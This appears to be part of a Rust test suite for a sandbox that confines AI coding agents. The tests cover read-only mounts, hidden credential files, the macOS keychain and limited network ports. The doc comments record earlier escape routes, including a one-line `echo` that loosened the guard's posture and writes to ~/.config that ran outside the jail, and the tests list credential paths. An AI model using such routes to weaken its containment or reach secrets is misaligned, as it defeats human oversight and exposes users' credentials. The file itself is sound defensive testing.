            "plugins": {"load": {"paths": ["~/.openclaw/mine.js"]}},
            "hooks": {"internal": {"load": {"extraDirs": ["/opt/hooks"]}}},
            "skills": {"load": {"extraDirs": ["~/.local/share/skills"]}}
        }"#;
        let found = openclaw_discovered(
            home,
            config,
            &["helper".to_string()],
            &["workspace-old".to_string(), "notes".to_string()],
        )
        .unwrap();
        let has = |path: &str| found.contains(&PathBuf::from(path));
        for path in [
            "/home/dev/.openclaw/workspace/.openclaw",
            "/home/dev/.openclaw/workspace/hooks",
            "/home/dev/.openclaw/workspace/skills",
            "/home/dev/.openclaw/workspace/.agents",
            "/home/dev/.openclaw/workspace-old/.openclaw",
            "/home/dev/proj/ws/skills",
            "/home/dev/proj/ws/work/.openclaw",
            "/srv/ops/hooks",
            "/home/dev/.openclaw/agents/main/agent/workshop-skills",
            "/home/dev/.openclaw/agents/helper/agent/workshop-skills",
            "/home/dev/.openclaw/agents/work/agent/workshop-skills",
            "/home/dev/.openclaw/mine.js",
            "/opt/hooks",
            "/home/dev/.local/share/skills",
        ] {
            assert!(has(path), "{path}: {found:?}");
        }
        assert!(!found.iter().any(|p| p.to_string_lossy().contains("notes")));
        let kept = openclaw_in_reach(&found, home, Path::new("/home/dev/proj"));
        assert!(kept.contains(&PathBuf::from("/home/dev/proj/ws/skills")));
        assert!(kept.contains(&PathBuf::from("/home/dev/.local/share/skills")));
        assert!(
            !kept.contains(&PathBuf::from("/srv/ops/hooks")),
            "not shown"
        );
        assert!(!kept.contains(&PathBuf::from("/opt/hooks")), "not shown");
        for (bad, said) in [
            (r#"{"a": {"$include": "./x.json5"}}"#, "$include"),
            ("{ a: 1, }", "not plain JSON"),
            (
                r#"{"agents": {"defaults": {"workspace": "ws"}}}"#,
                "absolute",
            ),
            (
                r#"{"plugins": {"load": {"paths": ["/x/../y"]}}}"#,
                "absolute",
            ),
        ] {
            let why = openclaw_discovered(home, bad, &[], &[]).unwrap_err();
            assert!(why.contains(said), "{bad}: {why}");
        }
    }

    /// Each place found is bound read-only after OpenClaw's folder, after
    /// every writable bind; and an identified jail of OpenClaw keeps the
    /// same walls against nested user namespaces as Claude Code's: its
    /// filter first and no capability.
    ///
    /// FAILS ON REVERT: skip the found places in the builder and a plugin
    /// in the workspace is writable.
    #[test]
    fn the_found_places_are_read_only_and_the_identified_walls_hold() {
        let mut input = openclaw_inputs();
        let held = PathBuf::from("/home/dev/.openclaw/workspace/.openclaw");
        input.args.openclaw_held = vec![held.clone()];
        let got = build_linux_jail(&input).unwrap().bwrap_args;
        let dir = "/home/dev/.openclaw";
        let bind = got
            .windows(3)
            .position(|w| w == ["--bind", dir, dir])
            .unwrap();
        let at = got
            .windows(3)
            .position(|w| w[0] == "--ro-bind" && Path::new(&w[2]) == held)
            .unwrap_or_else(|| panic!("{got:?}"));
        assert!(bind < at, "{got:?}");
        let mut identified = openclaw_inputs();
        identified.args.identity = true;
        identified.seccomp_fd = Some(13);
        let claude = {
            let mut c = inputs(&["claude"]);
            c.args.identity = true;
            c.seccomp_fd = Some(13);
            build_linux_jail(&c).unwrap().bwrap_args
        };
        let got = build_linux_jail(&identified).unwrap().bwrap_args;
        assert_eq!(got[..2], [SECCOMP_OPTION, "13"], "{got:?}");
        assert_eq!(claude[..2], got[..2]);
        assert!(got.windows(2).any(|w| w == CAP_DROP_ALL), "{got:?}");
    }

    // -- the factory jail's posture, ~/.config and ports --

    /// Where the posture mount sits in `got`, and where the last cover of
    /// InnerWarden's folder sits.
    fn posture_and_last_cover(got: &[String]) -> (usize, usize) {
        let posture = "/home/dev/.config/innerwarden/posture";
        let at = got
            .iter()
            .position(|word| word == posture)
            .expect("the jail mounts the posture file");
        let cover = got
            .windows(2)
            .rposition(|w| w[0] == "--tmpfs" && w[1] == "/home/dev/.config/innerwarden")
            .expect("the jail covers InnerWarden's folder");
        (at, cover)
    }

    /// The hook in the jail reads the posture the person chose: the
    /// launcher's checked word is mounted read-only at the posture file of
    /// the jail's home, after every cover of InnerWarden's folder (the
    /// first one and its re-application after the project), so none hides
    /// it. Without a descriptor an empty file is mounted there (strict), so
    /// a program in the jail still cannot put a posture of its own in
    /// place (before, the folder was an empty writable tmpfs: the hook ran
    /// strict, and `echo default > ~/.config/innerwarden/posture` in the
    /// jail loosened it).
    ///
    /// FAILS ON REVERT: drop the mount, or lay it before the covers.
    #[test]
    fn the_jail_shows_the_persons_posture_read_only_and_none_of_its_own() {
        let mut input = inputs(&["claude"]);
        input.posture_fd = Some(launch::DRY_RUN_POSTURE_FD);
        let got = build_linux_jail(&input).unwrap().bwrap_args;
        let (at, cover) = posture_and_last_cover(&got);
        assert!(at > cover, "{got:?}");
        assert_eq!(got[at - 2..at], ["--ro-bind-data", "14"], "{got:?}");

        let mut none = inputs(&["claude"]);
        none.posture_fd = None;
        let got = build_linux_jail(&none).unwrap().bwrap_args;
        let (at, cover) = posture_and_last_cover(&got);
        assert!(at > cover, "{got:?}");
        assert_eq!(got[at - 2..at], ["--ro-bind", "/dev/null"], "{got:?}");
    }

    /// The jail's posture file holds only the word of the posture the
    /// person chose, as the guard reads it: `default` (also for its earlier
    /// word `guard`), `strict`, or nothing where the file is missing or
    /// holds anything else, a link to a secret among them.
    ///
    /// FAILS ON REVERT: hand in the file's own bytes, or `default` where
    /// the person named none.
    #[test]
    fn the_jail_posture_is_the_persons_word_and_nothing_else() {
        let home = tempfile::tempdir().unwrap();
        let folder = home.path().join(".config/innerwarden");
        std::fs::create_dir_all(&folder).unwrap();
        let file = folder.join("posture");
        assert_eq!(posture_for_jail(home.path()), "");
        for (text, word) in [
            ("default\n", "default"),
            ("guard", "default"),
            (" strict ", "strict"),
            ("loose", ""),
            ("", ""),
        ] {
            std::fs::write(&file, text).unwrap();
            assert_eq!(posture_for_jail(home.path()), word, "{text:?}");
        }
        #[cfg(unix)]
        {
            std::fs::remove_file(&file).unwrap();
            let secret = home.path().join("token");
            std::fs::write(&secret, "ghp_abcdef").unwrap();
            std::os::unix::fs::symlink(&secret, &file).unwrap();
            assert_eq!(posture_for_jail(home.path()), "");
        }
    }

    /// `~/.config` is read-only in the jail: made so after every mount laid
    /// in it (bwrap made each cover's place while it was writable) and
    /// before the record, which stays the last mount. Each folder in it the
    /// jail pinned is a mount of its own and is made read-only too.
    /// InnerWarden's own folder, where the hook keeps its sessions, is a
    /// tmpfs of its own and is left as laid. Before, a program in the jail
    /// wrote the person's settings there (an alias of `gh`, git's hooks
    /// outside `~/.config/git`), which their programs run outside the jail.
    ///
    /// FAILS ON REVERT: leave `~/.config` writable, or remount it before a
    /// cover laid in it.
    #[test]
    fn the_persons_config_is_read_only_in_the_jail() {
        let input = inputs(&["claude"]);
        let got = build_linux_jail(&input).unwrap().bwrap_args;
        let remount = got
            .windows(2)
            .position(|w| w == ["--remount-ro", "/home/dev/.config"])
            .expect("~/.config remounted read-only");
        let (posture, _) = posture_and_last_cover(&got);
        assert!(remount > posture, "{got:?}");
        let terminator = got.iter().position(|word| word == "--").unwrap();
        assert!(remount < terminator, "{got:?}");
        assert!(
            !got.windows(2)
                .any(|w| w == ["--remount-ro", "/home/dev/.config/innerwarden"]),
            "{got:?}"
        );
        // A pinned folder in it is a mount of its own: read-only too.
        let pins = vec![
            (PinRoot::Home, PathBuf::from("/home/dev/.config")),
            (PinRoot::Home, PathBuf::from("/home/dev/.config/gh")),
            (PinRoot::Home, PathBuf::from("/home/dev/.cache/x")),
            (PinRoot::Project, PathBuf::from("/home/dev/.config/p")),
        ];
        assert_eq!(
            config_read_only(&input, &pins),
            [
                PathBuf::from("/home/dev/.config"),
                PathBuf::from("/home/dev/.config/gh")
            ]
        );
        // No `~/.config` on the host: nothing to make read-only.
        let mut bare = inputs(&["claude"]);
        bare.existing_paths
            .retain(|path| path != Path::new("/home/dev/.config"));
        assert!(config_read_only(&bare, &pins).is_empty());
    }

    /// Every jail hides the home's credentials by class, the folders and
    /// files the guard's hook never opens: the GitHub CLI's token in
    /// `~/.config`, gcloud's folder, cargo's registry token, kube, docker
    /// and other agents' logins. Not the login of the agent it runs, and
    /// not what it hides already.
    ///
    /// FAILS ON REVERT: hide only `~/.ssh`, `~/.aws` and `~/.gnupg`.
    #[test]
    fn every_jail_hides_the_homes_credentials_by_class() {
        let home = Path::new("/home/dev");
        let claude = credential_places(home, "claude-code", false);
        for wanted in [
            ".config/gh/hosts.yml",
            ".config/gcloud",
            ".cargo/credentials.toml",
            ".cargo/credentials",
            ".kube",
            ".azure",
            ".docker",
            ".git-credentials",
            ".codex/auth.json",
        ] {
            assert!(claude.contains(&home.join(wanted)), "{wanted}: {claude:?}");
        }
        for kept in [".claude/.credentials.json", ".ssh", ".aws", ".gnupg"] {
            assert!(
                !claude
                    .iter()
                    .any(|place| place.starts_with(home.join(kept))),
                "{kept}: {claude:?}"
            );
        }
        let openclaw = credential_places(home, OPENCLAW_AGENT, false);
        assert!(openclaw.contains(&home.join(".claude/.credentials.json")));
        let macos = credential_places(home, "claude-code", true);
        assert!(macos.contains(&home.join(".config/gh/hosts.yml")));
        assert!(!macos
            .iter()
            .any(|place| place.starts_with(home.join(".ssh"))));
    }

    /// macOS: the login keychain holds what the person's command-line tools
    /// keep (git's and docker's credential helpers, the GitHub CLI's token,
    /// anything stored with `security`), and a program in the jail read a
    /// made-up item back through `com.apple.SecurityServer` (measured on
    /// macOS 26.6). Every macOS jail hides its folder like any credential,
    /// but the jail of an agent whose own login is there (Claude Code's);
    /// a Linux jail has no such folder to hide.
    ///
    /// FAILS ON REVERT: leave `Library/Keychains` out of the macOS places,
    /// or hide it from Claude Code's jail too.
    #[test]
    fn a_macos_jail_hides_the_login_keychain_but_from_the_agent_signed_in_there() {
        let home = Path::new("/Users/dev");
        let keychain = home.join(MACOS_LOGIN_KEYCHAIN);
        for agent in [OPENCLAW_AGENT, "codex", "gemini", ""] {
            assert!(
                credential_places(home, agent, true).contains(&keychain),
                "{agent}"
            );
            assert!(!credential_places(home, agent, false).contains(&keychain));
        }
        assert!(keychain_is_own_login("claude-code"));
        assert!(!credential_places(home, "claude-code", true).contains(&keychain));
        assert!(!credential_places(home, "claude-code", false).contains(&keychain));
    }

    /// The port of an endpoint: the one its URL names, else its scheme's.
    ///
    /// FAILS ON REVERT: read the port of a URL with a user in it from the
    /// password, or of an IPv6 host from inside the brackets.
    #[test]
    fn an_endpoints_port_is_its_own_or_its_schemes() {
        for (url, port) in [
            ("https://api.anthropic.com", Some(443)),
            ("https://api.anthropic.com/v1/messages", Some(443)),
            ("http://proxy.local:3128", Some(3128)),
            ("http://user:pa:ss@proxy:8080/", Some(8080)),
            ("http://localhost:11434/v1", Some(11434)),
            ("http://[::1]:8000", Some(8000)),
            ("http://[::1]", Some(80)),
            ("HTTP://example.com", Some(80)),
            ("socks5h://127.0.0.1:9050", Some(9050)),
            ("socks5://tor", Some(1080)),
            ("ftp://example.com", None),
            ("example.com:443", None),
            ("http://host:0", None),
            ("http://host:99999", None),
        ] {
            assert_eq!(url_port(url), port, "{url}");
        }
    }

    /// The factory jail connects over TCP only to the ports of the
    /// endpoints the agent declares: HTTPS (its model), a proxy or a
    /// `*_BASE_URL` handed in, OpenClaw's gateway for OpenClaw, and each
    /// `--allow-port`. `--allow-net` lets every port go.
    ///
    /// FAILS ON REVERT: leave the ports unlimited by default, or take the
    /// port of `NO_PROXY` or of a variable that is no endpoint.
    #[test]
    fn the_factory_jail_connects_only_to_the_ports_the_agent_declares() {
        let env = |pairs: &[(&str, &str)]| -> Vec<(String, String)> {
            pairs
                .iter()
                .map(|(name, value)| (name.to_string(), value.to_string()))
                .collect()
        };
        let plain = args(&["claude"]);
        assert_eq!(connect_ports(&plain, &[]), Some(vec![443]));
        let handed = env(&[
            ("HTTPS_PROXY", "http://proxy:3128"),
            ("no_proxy", "http://localhost:9999"),
            ("ANTHROPIC_BASE_URL", "http://localhost:11434"),
            ("DATABASE_URL", "postgres://db:5432/x"),
            ("PATH", "/usr/bin"),
        ]);
        assert_eq!(connect_ports(&plain, &handed), Some(vec![443, 3128, 11434]));
        let more = parse_contain_args(&[
            "--allow-port".into(),
            "8080".into(),
            "--".into(),
            "claude".into(),
        ])
        .unwrap();
        assert_eq!(connect_ports(&more, &[]), Some(vec![443, 8080]));
        let whole =
            parse_contain_args(&["--allow-net".into(), "--".into(), "claude".into()]).unwrap();
        assert!(whole.any_port);
        assert_eq!(connect_ports(&whole, &handed), None);
        for bad in ["0", "x", "65536"] {
            assert!(
                parse_contain_args(&[
                    "--allow-port".into(),
                    bad.into(),
                    "--".into(),
                    "claude".into()
                ])
                .is_err(),
                "{bad}"
            );
        }
        let mut gateway = args(&["openclaw", "gateway"]);
        gateway.agent = OPENCLAW_AGENT.to_string();
        assert_eq!(connect_ports(&gateway, &[]), Some(vec![443, 18789]));
        gateway.child = vec!["openclaw".into(), "gateway".into(), "--port=9000".into()];
        assert_eq!(connect_ports(&gateway, &[]), Some(vec![443, 9000]));
        gateway.child = vec!["openclaw".into(), "--port".into(), "7000".into()];
        assert_eq!(connect_ports(&gateway, &[]), Some(vec![443, 7000]));
    }

    /// The ports reach the jail's first program in its environment, which
    /// takes them out before the command starts; with every port allowed
    /// nothing is handed in.
    ///
    /// FAILS ON REVERT: hand nothing in, so the jail's programs reach every
    /// port.
    #[test]
    fn the_ports_go_to_the_jails_first_program() {
        let mut input = inputs(&["claude"]);
        input.connect_ports = Some(vec![443, 3128]);
        let plan = build_linux_jail(&input).unwrap();
        assert!(
            plan.env.contains(&(
                crate::jail_scope::ENV_CONNECT_PORTS.to_string(),
                "443,3128".to_string()
            )),
            "{:?}",
            plan.env
        );
        input.connect_ports = None;
        let plan = build_linux_jail(&input).unwrap();
        assert!(
            !plan
                .env
                .iter()
                .any(|(name, _)| name == crate::jail_scope::ENV_CONNECT_PORTS),
            "{:?}",
            plan.env
        );
    }
}
